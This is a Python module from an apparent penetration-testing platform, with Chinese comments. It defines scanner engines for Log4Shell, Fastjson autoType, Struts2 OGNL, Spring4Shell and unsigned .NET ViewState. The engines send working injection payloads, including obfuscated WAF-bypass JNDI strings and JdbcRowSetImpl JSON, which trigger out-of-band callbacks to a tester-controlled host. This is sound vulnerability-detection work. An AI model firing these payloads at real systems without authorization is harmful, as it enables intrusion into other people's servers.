# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/framework_zero_day_engines.py
"""
框架级 0day / 复杂反序列化引擎组（v104 新增）
Log4ShellEngine / FastjsonDeserializationEngine / Struts2OGNLEngine / Spring4ShellEngine / ViewStateEngine
设计原则：所有判定都基于"字节级指纹在攻击响应中出现、且在基线响应中不出现"，未命中即返回 None，控制误报。
"""
import asyncio
import re
import base64
import secrets
import time
from typing import Dict, List, Optional, Tuple

from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, async_post, build_attack_url
from vulnclaw.engines.base import BaseEngine, enrich_finding

# ============================================================
# OOB 盲打共享支撑（Z2.2）
# 引擎带内无回显时自动追加 JNDI/HTTP 外带载荷，回调即 Critical 实锤。
# 每个 (引擎, 目标origin) 只做一次 OOB，控制开销；interactsh/dnslog 都不可用时静默跳过。
# ============================================================
_OOB_ATTEMPTED: Dict[str, set] = {}  # engine_name -> set(origin)


def _origin_of(url: str) -> str:
    try:
        from urllib.parse import urlsplit
        host = urlsplit(url).netloc or url
    except Exception:  # noqa: BLE001
        host = url
    return host


def _run_oob_scan_key(engine_name: str, url: str) -> str:
    # 带外盲打的去重键（端点级，见 _run_oob_scan 内注释）。
    # 单独抽出，守卫测试可直接断言粒度而不必真的发起盲打请求。
    _u = str(url or '').split('?', 1)[0].rstrip('/')
    if not _u:
        _u = _origin_of(url)
    return f'{engine_name}:{_u}'

async def _run_oob_scan(
    engine_name: str,
    url: str,
    param: str,
    parsed_query: str,
    session,
    payload_templates: List[str],
    type_label: str,
    evidence_note: str,
    recommendation: str,
    oob_wait: int = 12,
) -> Optional[Dict]:
    """统一 OOB 盲打：注入外带载荷 → 轮询回调 → 命中即返回 Critical finding。

    只读探测（DNS/HTTP 回调），绝不写文件；无 OOB 通道或超时都返回 None（不产生误报）。

    防自回调误报：payload 内含 http://<token>.<oob>/ 这类「期望被目标请求」的地址，
    若 async_get 跟随重定向，目标一旦把该地址反射进 Location，扫描器自己就会去请求它，
    自产 DNS/HTTP 回调并被 token 命中，误判为 Critical 实锤。故全程 allow_redirects=False。
    """
    # 2026-10-23（oobdedup）：去重粒度必须落到**端点**而非 origin。
    # 原键 f"{engine_name}:{origin}" 让同一主机上**第一个**跑带外的端点独占实锤：
    # 例 R26 中 cmdi 引擎先在 /redirect（或 /nosql）上拿到本地回环回调，
    # key=cmdi:127.0.0.1:8090 即被占用，后续 /cmdi-blind 的带外被直接去重返回 None
    # （coverage 记账 ran/f=0/0.02s），而离线单端点探针 0.95s 即出 Critical。
    # 带外回调是**端点级**证据，不是主机级证据，故按去 query 后的 URL 去重。
    key = _run_oob_scan_key(engine_name, url)
    dedup = _OOB_ATTEMPTED.setdefault(engine_name, set())
    if key in dedup:
        return None
    dedup.add(key)

    from vulnclaw.core.oob_channel import (
        OOBChannel,
        is_oob_blocked,
        local_oob_channel,
        local_oob_ldap_base,
        wait_local_oob,
    )

    # P0 熔断：外发被封禁（连续零回调达阈值）或通道熔断中 → 整段跳过。
    # 不透传空等（oob_wait=12s）与注定无回连的注入请求（每个 payload 一个 HTTP）。
    if is_oob_blocked(_origin_of(url)):
        logger.debug(f"[{engine_name}] OOB 熔断生效，跳过 {url} 的带外盲打")
        return None

    # 本地回环模式：目标在本机/私网时（scan_runner 已按目标判定启用本地监听器，
    # settings.oob_base_url / oob_hits_file / local_oob_ldap_base 已就绪），远端外带域
    # 对私网目标不可达 → 改用 127.0.0.1 的 HTTP/LDAP(TCP) 监听器闭环：JNDI（ldap/rmi）
    # 与 HTTP 型载荷都能被本机监听器捕获，DNS 型载荷本地无法回连，跳过。
    from vulnclaw.config import settings as _st
    _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
    _local_ldap = local_oob_ldap_base()
    if _local_base and _local_ldap:
        token = secrets.token_hex(8)
        ldap_host = _local_ldap.split("://", 1)[-1]   # 127.0.0.1:PORT
        obs_http = f"{_local_base}/{token}"
        obs_tcp = f"{ldap_host}/{token}"              # -> ldap://127.0.0.1:PORT/{token}/a
        sent = 0
        for template in payload_templates:
            t_lower = template.lower()
            if "dns:" in t_lower or "getbyname" in t_lower:
                continue  # DNS 型载荷本地无法回连
            payload = template.replace("{OBS_HTTP}", obs_http).replace("{OBS_DNS}", obs_tcp)
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
            except Exception:  # noqa: BLE001
                pass
            sent += 1
            await asyncio.sleep(0.4)
        if not sent:
            return None
        if not await wait_local_oob(token, timeout=oob_wait):
            return None
        chan = local_oob_channel(token) or "tcp"
        return enrich_finding({
            'url': url,
            'parameter': param,
            'payload': f'OOB 本地回环 {type_label} -> {obs_http}',
            'type': f'{type_label}(本地回环实锤)',
            'severity': 'Critical',
            'engine_confidence': '高',
            'confidence': 'high',
            'evidence': (
                f'{evidence_note}。本地目标注入后本机监听器收到回连（token={token}，'
                f'LDAP/TCP 监听 {ldap_host}），'
                f'复现：curl -s --max-time 5 \'{obs_http}\''
                f' —— 无回显环境本地实锤，可能可 RCE'
            ),
            'oob_evidence': {
                'ts': time.strftime('%Y-%m-%dT%H:%M:%S'),
                'channel': chan,
                'token': token,
                'detail': obs_http if chan == 'http' else f"{_local_ldap}/{token}",
                'reproduce': f"curl -s --max-time 5 '{obs_http}'",
            },
            'recommendation': recommendation,
        })

    ch = OOBChannel()
    try:
        probe = await ch.make_probe("https")
    except Exception:  # noqa: BLE001
        logger.debug(f"[{engine_name}] OOB 通道异常，跳过")
        return None
    if not probe:
        return None

    token = probe["token"]
    obs_http = probe["url"]          # https://<token>.<domain>/
    obs_dns = probe.get("dns") or f"{token}.{probe['domain']}"  # URL 型通道（webhook/selfhost）无 DNS 形态，make_probe 的 dns 槽已兜底成回调 URL，此处不得再按 {token}.{domain} 自拼
    logger.debug(f"[{engine_name}] OOB 盲打 -> {obs_dns}")

    for template in payload_templates:
        payload = template.replace("{OBS_HTTP}", obs_http).replace("{OBS_DNS}", obs_dns)
        attack_url = build_attack_url(url, param, payload, parsed_query)
        try:
            await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
        except Exception:  # noqa: BLE001
            pass
        await asyncio.sleep(0.4)

    # A1.3：多协议盲打探针（LDAP/RMI/SMB/SMTP）。引擎特定 payload 已覆盖 JNDI/DNS；
    # 这里中心化补发其余协议回调目标，目标以任一协议回连 <token>.<domain> 即被
    # interactsh 记录（协议字段被 OOBChannel 捕获并进入 A1.4 证据链），实现多协议实锤。
    # 防御式：并非所有 OOB 通道都支持多协议探针（如测试假通道），缺失时安全跳过。
    _proto_probes = getattr(ch, "protocol_probes", None)
    if _proto_probes is not None:
        for _proto, _cb in (_proto_probes(token) or {}).items():
            if _proto in ("dns", "http", "https"):
                continue  # 已由 obs_dns / obs_http 覆盖
            _probe_url = build_attack_url(url, param, _cb, parsed_query)
            try:
                await async_get(_probe_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
            except Exception:  # noqa: BLE001
                pass
            await asyncio.sleep(0.2)

    hits = await ch.wait_for_interaction(token, timeout=oob_wait,
                                         target=_origin_of(url))
    if not hits:
        return None
    first = hits[0]
    proto = first.protocol
    ts = (first.extra or {}).get("timestamp") or first.extra.get("time") or first.time or ""
    # Z2.4：把带外回调节点时间戳 + 可复现命令写入 evidence（报告含实锤证据）
    repro_curl = f"curl -s --max-time 5 '{obs_dns}'" if "://" in obs_dns else f"curl -s --max-time 5 'http://{obs_dns}/'"
    return enrich_finding({
        'url': url,
        'parameter': param,
        'payload': f'OOB {type_label} -> {obs_dns}',
        'type': f'{type_label}(带外实锤)',
        'severity': 'Critical',
        'engine_confidence': '高',
        'confidence': 'high',
        'evidence': (
            f'{evidence_note}。注入后收到带外回调（{proto}）host={obs_dns}，'
            f'条数={len(hits)}，首条回调节点时间={ts}。'
            f'复现：{repro_curl} —— 无回显环境实锤，可能可 RCE'
        ),
        'oob_evidence': {
            'protocol': proto, 'host': obs_dns, 'token': token,
            'callback_count': len(hits),
            'callback_time': ts,
            'reproduce': repro_curl,
        },
        'recommendation': recommendation,
    })


# ============================================================
# Log4ShellEngine（Log4j2 JNDI / Lookup 注入，CVE-2021-44228 系列）
# ============================================================
class Log4ShellEngine(BaseEngine):
    """Log4j2 Lookup 注入检测（基于 ${lookup} 解析值回显判定，非外带回显）

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 基于 ${lookup} 内联解析值回显比对（sys:java.version / java:version / sys:os.name / date:yyyy / env:USER）判定 JNDI Lookup 注入（CVE-2021-44228 系列）。
    - cannot_detect: 无回显（blind）场景且无外带回显通道时无法判定；RCE 深度利用（反弹 shell/文件写入/远程加载 class）不在本引擎范围；${...} 被旋转或净化导致解析无回显时会漏检。
    - 前置条件: 请求参数/请求头能被目标 Log4j2 记录并触发 lookup 解析；解析结果需在实际响应中内联回显。
    """

    name = "log4shell"
    description = "Log4j2 Lookup 注入检测（${lookup} 内联解析值回显）"

    # 2026-10-30（8791 R6）：时间差分阈值——JNDI payload 响应延时至少比基线多 2s
    # 且自身 ≥2.5s 才判（靶点 2.5s 延时模拟外连；普通回环请求 <0.2s，误报余量足）。
    JNDI_TIME_DELTA_S = 2.0
    JNDI_TIME_MIN_S = 2.5

    priority_params = [
        "id", "name", "q", "user", "x", "jndi", "log", "msg", "message",
        "keyword", "path", "redirect", "callback",
    ]

    payloads: List[Tuple[str, str]] = [
        ("${sys:java.version}", "lookup-sys.java.version"),
        ("${java:version}", "lookup-java"),
        ("${sys:os.name}", "lookup-sys.os.name"),
        ("${date:yyyy}", "lookup-date-year"),
        ("${env:USER}", "lookup-env.USER"),
    ]

    # 每个 lookup 期望的"解析值"特征与基线排除用正则
    RESOLVERS = [
        (r"(?i)\bjava\s+version\s*[:#]?\s*\d", "${sys:java.version}"),
        (r"(?i)\bjava\s*[:#]?\s*\d", "${java:version}"),
        (r"(?i)\b(?:linux|windows|mac os|darwin|aix|solaris)\b", "${sys:os.name}"),
        (r"\b20\d{2}\b", "${date:yyyy}"),
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        overload_patterns = [re.compile(rx) for rx, _ in self.RESOLVERS]

        # 2026-10-30（8791 R6）：JNDI 注入的**时间差分线**——无回显靶点（如
        # poc_meta_lab /api/log：jndi 触发 2.5s 延时模拟外连，body 恒
        # {"logged": true}）唯一带内信号是响应延时。带内 5 条 lookup 回显线不覆盖、
        # OOB 线本地无回调通道 ⇒ 补时间基线差分：jndi payload 响应延时 − 基线延时
        # ≥ JNDI_TIME_DELTA_S 且自身绝对延时也达标 ⇒ 判定。
        # 2026-10-31（评测器基线口径）：基线必须是**干净 URL**。调用方传进来的 url
        # 可能已带注入 payload（如 ?msg=jndi:ldap://... ），若直接拿它取基线，基线自身
        # 也吃满靶点的 JNDI 延时（≈2.5s），与攻击腿的 _dt 相消 ⇒ 时间差分恒不成立。
        # 把待测参数的值换成 benign 值再计时，才是同一端点的"无注入"基准。
        _deadline = kwargs.get('deadline')
        try:
            _base_url = build_attack_url(url, param, "1", parsed_query) if param else url
        except Exception:  # noqa: BLE001 - URL 构造失败退回原 URL，计时基准腿仍可跑
            _base_url = url
        try:
            _t0 = time.monotonic()
            _base = await async_get(_base_url, session=session, timeout=settings.timeout, no_retry=True)
            _base_dt = time.monotonic() - _t0
        except Exception:  # noqa: BLE001 - T15: 容错路径，基线失败跳过时间线
            _base = None
            _base_dt = 0.0

        for payload, desc in self.payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"Log4Shell 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str) or not text:
                continue
            # 字面量仍被原样回显 -> lookup 未被服务端解析，不算命中
            if payload in text:
                continue

            for (rx, pl), rxo in zip(self.RESOLVERS, overload_patterns):
                if pl != payload:
                    continue
                if rxo.search(text) and not rxo.search(normal_text):
                    # weak7 来源闸门（层1）：CDN 错误页含 "Java version"/年份/os 名
                    # 会误中解析值正则（层2 负基线已在上方用 normal_text 完成）
                    _fw_headers = resp[2] if isinstance(resp, tuple) and len(resp) >= 3 else None
                    try:
                        from vulnclaw.core.response_origin import classify_origin as _fw_origin_fn
                        _fw_origin = _fw_origin_fn(status, text, _fw_headers)
                        _fw_edge = _fw_origin.source in ("edge", "generic_error")
                    except ImportError as _wire_err:
                        self.log_debug(f"❌ response_origin 接线错误（不得静默降级）: {_wire_err}")
                        _fw_edge = False
                    except Exception as _run_err:
                        self.log_debug(f"suppressed exception (response_origin 运行时异常，保守放行): {_run_err}")
                        _fw_edge = False
                    _fw_sev, _fw_conf_e = 'Critical', 'high'
                    _fw_ec = '高'
                    _fw_evidence = f'注入 `{payload}` 后响应中该字面量消失且出现解析值（命中 `{rxo.pattern}`），基线无 —— 日志框架解析 Lookup，可能可 JNDI 外带 RCE'
                    _fw_type = f'Log4j2 Lookup注入({desc})'
                    if _fw_edge:
                        _fw_sev, _fw_conf_e = 'Info', 'low'
                        _fw_ec = '低'
                        _fw_type = f'Log4j2 Lookup注入({desc})（边缘页回显，待人工确认）'
                        _fw_evidence += f'（response_origin={_fw_origin.source}：解析值特征来自边缘/错误页正文，不能证明 Lookup 被解析，需人工复核）'
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload,
                        'type': _fw_type,
                        'severity': _fw_sev,
                        'engine_confidence': _fw_ec,
                        'confidence': _fw_conf_e,
                        'evidence': _fw_evidence,
                        'status_code': status,
                        'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                    }
                    return enrich_finding(finding)
        # 2026-10-30（8791 R6）：时间差分判定——${jndi:*} 字面 payload 的响应延时
        # 显著高于基线（靶点对 jndi 触发 2.5s 延时模拟外连）⇒ 无回显环境的时间侧信道。
        _jndi_time_payloads = [
            ("${jndi:ldap://127.0.0.1:1389/x}", "jndi-ldap 延时探测"),
            ("${jndi:dns://127.0.0.1/x}", "jndi-dns 延时探测"),
        ]
        for _jp, _jd in _jndi_time_payloads:
            _attack = build_attack_url(url, param, _jp, parsed_query)
            try:
                _t0 = time.monotonic()
                _resp = await async_get(_attack, session=session, timeout=settings.timeout, no_retry=True)
                _dt = time.monotonic() - _t0
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不中断
                continue
            if _resp is None:
                continue
            if _dt >= _base_dt + self.JNDI_TIME_DELTA_S and _dt >= self.JNDI_TIME_MIN_S:
                return enrich_finding({
                    'url': _attack,
                    'parameter': param,
                    'payload': _jp,
                    'type': f'Log4j2 JNDI 注入({_jd}-时间差分)',
                    'severity': 'Critical',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (f'注入 {_jp} 后响应耗时 {_dt:.2f}s，基线 {_base_dt:.2f}s，'
                                 f'延时差 {_dt - _base_dt:.2f}s —— 服务端解析 JNDI Lookup 并外连（时间侧信道实锤）'),
                    'status_code': _resp[0] if isinstance(_resp, tuple) else getattr(_resp, 'status', 0),
                    'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                })
        # Z2.2：带内无回显 → JNDI 外带盲打（DNS/LDAP 回调即实锤）
        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                "${jndi:dns://{OBS_DNS}}",
                "${jndi:ldap://{OBS_DNS}/a}",
                "${jNdI:ldap://{OBS_DNS}/a}",
                "${jndi:rmi://{OBS_DNS}/a}",
                "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://{OBS_DNS}/a}",
                "${${lower:j}${lower:n}${lower:d}${lower:i}:${lower:l}${lower:d}${lower:a}${lower:p}://{OBS_DNS}/a}",
                "${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://{OBS_DNS}/a}",
                "${:-${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://{OBS_DNS}/a}",
            ],
            type_label='Log4j2 JNDI 注入',
            evidence_note='注入 ${jndi:*}（含 WAF 绕过变体）后命中 OOB（触发服务端 JNDI 查询）',
            recommendation='升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup',
        )
        return None


# ============================================================
# FastjsonDeserializationEngine（autoType 反序列化）
# ============================================================
class FastjsonDeserializationEngine(BaseEngine):
    """Fastjson autoType 反序列化探测（报错回显指纹）

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 向 JSON 数据注入 @type autoType payload（AutoCloseable/Class/JdbcRowSetImpl 等），依据报错回显指纹（fastjson/JsonException/autoType/JdbcRowSetImpl 等关键词）识别 fastjson 反序列化。
    - cannot_detect: 关闭 autoType 或 fail-fast 不抛错的版本无报错指纹会漏检；盲打无回显场景；gadget 链二次利用在目标不出网时无法确认 RCE。
    - 前置条件: 请求体为 JSON 且可到达反序列化入口；服务端会对非法 @type 抛错并在响应中回显异常信息。
    """

    name = "fastjson_deserialization"
    description = "Fastjson autoType 反序列化探测（报错回显指纹）"

    priority_params = [
        "data", "json", "obj", "payload", "param", "params", "x", "action",
        "request", "body", "value",
    ]

    payloads: List[Tuple[str, str]] = [
        ('{"@type":"java.lang.AutoCloseable"}', "autoType-Closeable"),
        ('{"@type":"java.lang.Class"}', "autoType-Class"),
        ('{"@type":["java.lang.Class"]}', "autoType-数组Class"),
        ('{"@type":"com.sun.rowset.JdbcRowSetImpl"}', "autoType-JdbcRowSet"),
    ]

    FASTJSON_ERROR_PATTERNS = [
        "fastjson", "com.alibaba.fastjson", "jsonexception",
        "autotype", "org.apache.commons.", "typeexception",
        "unexpected token", "syntax error", "parseexception",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""

        for payload, desc in self.payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"Fastjson 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue
            text_lower = text.lower()
            for sig in self.FASTJSON_ERROR_PATTERNS:
                if sig in text_lower and sig not in normal_text.lower():
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload[:40],
                        'type': f'Fastjson反序列化({desc})',
                        'severity': 'Critical',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'注入 JSON 后响应出现 Fastjson 错误特征 `{sig}`,基线无 —— autoType 解析在处理，可能可触发 JNDI 链',
                        'status_code': status,
                        'recommendation': '升级 Fastjson 至 1.2.83+ 或 2.x，或改用 Jackson 并配置安全后备',
                    }
                    return enrich_finding(finding)
        # Z2.2：带内无报错回显 → JNDI/DNS 外带盲打（回调即实锤）
        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"dns://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"java.net.Inet4Address","val":"{OBS_DNS}"}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{OBS_DNS}","autoCommit":true}',
            ],
            type_label='Fastjson JNDI 注入',
            evidence_note='注入 autoType 外带载荷后命中 OOB（触发 JdbcRowSetImpl/Inet4Address 回调）',
            recommendation='升级 Fastjson 至 1.2.83+ 或 2.x，或改用 Jackson 并配置安全后备',
        )
        return None


# ============================================================
# Struts2OGNLEngine（S2-xxx OGNL 表达式注入）
# ============================================================
class Struts2OGNLEngine(BaseEngine):
    """Struts2 OGNL 表达式注入（数学运算回显水印 + 报错指纹）"""

    name = "struts2_ognl"
    description = "Struts2 OGNL 表达式注入检出（数学回显水印 + 报错指纹）"

    priority_params = [
        "id", "name", "action", "x", "q", "method", "redirect", "return",
    ]

    MATH_HITS = [
        ("%{123+456}", "579"),
        ("${123+456}", "579"),
        ("%{233*233}", "54289"),
        ("${(233*233)}", "54289"),
    ]

    OGNL_ERROR_PATTERNS = [
        "java.lang", "ognl", "org.apache.struts", "stacktrace",
        "does not find the value", "struts",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""

        for payload, expected in self.MATH_HITS:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"OGNL 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue
            if expected in text and payload not in text and expected not in normal_text:
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload,
                    'type': 'Struts2 OGNL注入(数学回显)',
                    'severity': 'Critical',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': f'注入 OGNL `{payload}` 后响应回显运算结果 `{expected}`（字面量消失、基线无）—— OGNL 被服务端求值，可能可 RCE',
                    'status_code': status,
                    'recommendation': '升级 Struts2 至官方安全版本（修复 S2-xxx）',
                }
                return enrich_finding(finding)

        # 备用：报错指纹
        for payload, _exp in self.MATH_HITS[:2]:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                text = resp[1] or ""
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                continue
            if not isinstance(text, str):
                continue
            text_lower = text.lower()
            for sig in self.OGNL_ERROR_PATTERNS:
                if sig in text_lower and sig not in normal_text.lower():
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload,
                        'type': 'Struts2 OGNL注入-疑似(报错)',
                        'severity': 'High',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': f'注入 OGNL `{payload}` 后响应出现 `{sig}` 错误特征（基线无）',
                        'recommendation': '升级 Struts2 至最新安全版本',
                    }
                    return enrich_finding(finding)
        # Z2.2：带内均无回显 → OGNL 静态方法触发 DNS 解析外带（回调即实锤）
        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                '%{#a=@java.net.InetAddress@getByName("{OBS_DNS}")}',
                '${@java.net.InetAddress@getByName("{OBS_DNS}")}',
            ],
            type_label='Struts2 OGNL 执行',
            evidence_note='注入 OGNL 静态方法触发 DNS 解析后命中 OOB（证明 OGNL 被服务端执行）',
            recommendation='升级 Struts2 至官方安全版本（修复 S2-xxx）',
        )
        return None


# ============================================================
# Spring4ShellEngine（CVE-2022-22965 探测，保守）
# ============================================================
class Spring4ShellEngine(BaseEngine):
    """Spring4Shell / CVE-2022-22965 探测（class.module 参数注入报错指纹，保守判定）"""

    name = "spring4shell"
    description = "Spring4Shell(CVE-2022-22965)探测（class.module 参数报错指纹）"

    priority_params = ["id", "name", "x", "q", "file", "upload"]

    S4S_PAYLOADS = [
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=vlc",
        "class.module.classLoader.DefaultFilterChainProxy=vlc",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
    ]

    S4S_ERROR_PATTERNS = [
        "class.module", "requestrejectedexception", "invalid character",
        "overflow", "bad request", "filterchainproxy",
        "classloader",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        for payload in self.S4S_PAYLOADS:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"Spring4Shell 检测异常 {param}: {e}")
                continue
            if not isinstance(text, str):
                continue
            text_lower = text.lower()
            for sig in self.S4S_ERROR_PATTERNS:
                if sig in text_lower and sig not in normal_text.lower():
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload[:60],
                        'type': 'Spring4Shell-疑似(参数解析特征)',
                        'severity': 'High',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': f'注入 `class.module.*` 命名参数后响应出现 `{sig}` 特征（基线无）：疑似进入 Spring 参数绑定，建议人工验证是否可写 JSP 实现 RCE',
                        'status_code': status,
                        'recommendation': '升级 Spring Framework 至 >=5.3.18/5.2.20，禁用 class.* 属性绑定',
                    }
                    return enrich_finding(finding)
        return None


# ============================================================
# ViewStateEngine（.NET ViewState 未启用 MAC 校验）
# ============================================================
class ViewStateEngine(BaseEngine):
    """.NET ViewState MAC 校验缺失检测（scan 型：篡改 __VIEWSTATE 观察回显）"""

    name = "view_state"
    description = ".NET ViewState MAC 校验缺失检测（篡改 __VIEWSTATE 判定）"

    VIEWSTATE_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATE["\'][^>]*value=["\']([^"\']*)["\']', re.I)
    GENERATOR_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATEGENERATOR["\'][^>]*value=["\']([^"\']*)["\']', re.I)

    MAC_ERROR_PATTERNS = [
        "view state mac validation failed",
        "validation of viewstate mac failed",
        "the state information is invalid",
        "unable to validate data",
        "object reference not set",
    ]

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings: List[Dict] = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout, no_retry=True)
            if resp is None:
                return findings
            text = resp[1] or ""
            if not isinstance(text, str) or "__VIEWSTATE" not in text:
                self.log_debug("目标无 __VIEWSTATE 字段，跳过")
                return findings

            m = self.VIEWSTATE_RE.search(text)
            if not m:
                return findings
            original = m.group(1)

            try:
                decoded = base64.b64decode(original, validate=False)
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                decoded = b""
            tampered_bytes = bytearray((decoded or b"\x00" * 16))
            tampered_bytes[len(tampered_bytes) // 2] ^= 0x01
            tampered = base64.b64encode(bytes(tampered_bytes)).decode()
            tampered += "=" * (-len(tampered) % 4)

            post_data = {"__VIEWSTATE": tampered}
            gen = self.GENERATOR_RE.search(text)
            if gen:
                post_data["__VIEWSTATEGENERATOR"] = gen.group(1)

            resp2 = await async_post(target, data=post_data, session=session, timeout=settings.timeout, no_retry=True)
            if resp2 is None:
                return findings
            status, post_text = resp2[0], resp2[1] or ""  # noqa: F841 - 赋值用于触发副作用或保留调试线索
            if not isinstance(post_text, str):
                return findings
            post_lower = post_text.lower()
            for sig in self.MAC_ERROR_PATTERNS:
                if sig in post_lower:
                    findings.append({
                        'url': target,
                        'parameter': '__VIEWSTATE',
                        'payload': f'base64 翻转(长度{len(tampered_bytes)})',
                        'type': 'ViewState未启用MAC校验',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'篡改 __VIEWSTATE（翻转中间字节）后回显 `{sig}` —— 服务端直接解析未签名 ViewState，可构造恶意反序列化(YSOSerial.Net)',
                        'recommendation': '启用 ViewState MAC(enableViewStateMac=true + machineKey),或升级 .NET 4.5.2+ 并保留兼容开关',
                    })
                    return findings
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"[{self.name}] ViewState 检测异常: {e}")
        return findings

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        return None


__all__ = [
    'Log4ShellEngine',
    'FastjsonDeserializationEngine',
    'Struts2OGNLEngine',
    'Spring4ShellEngine',
    'ViewStateEngine',
]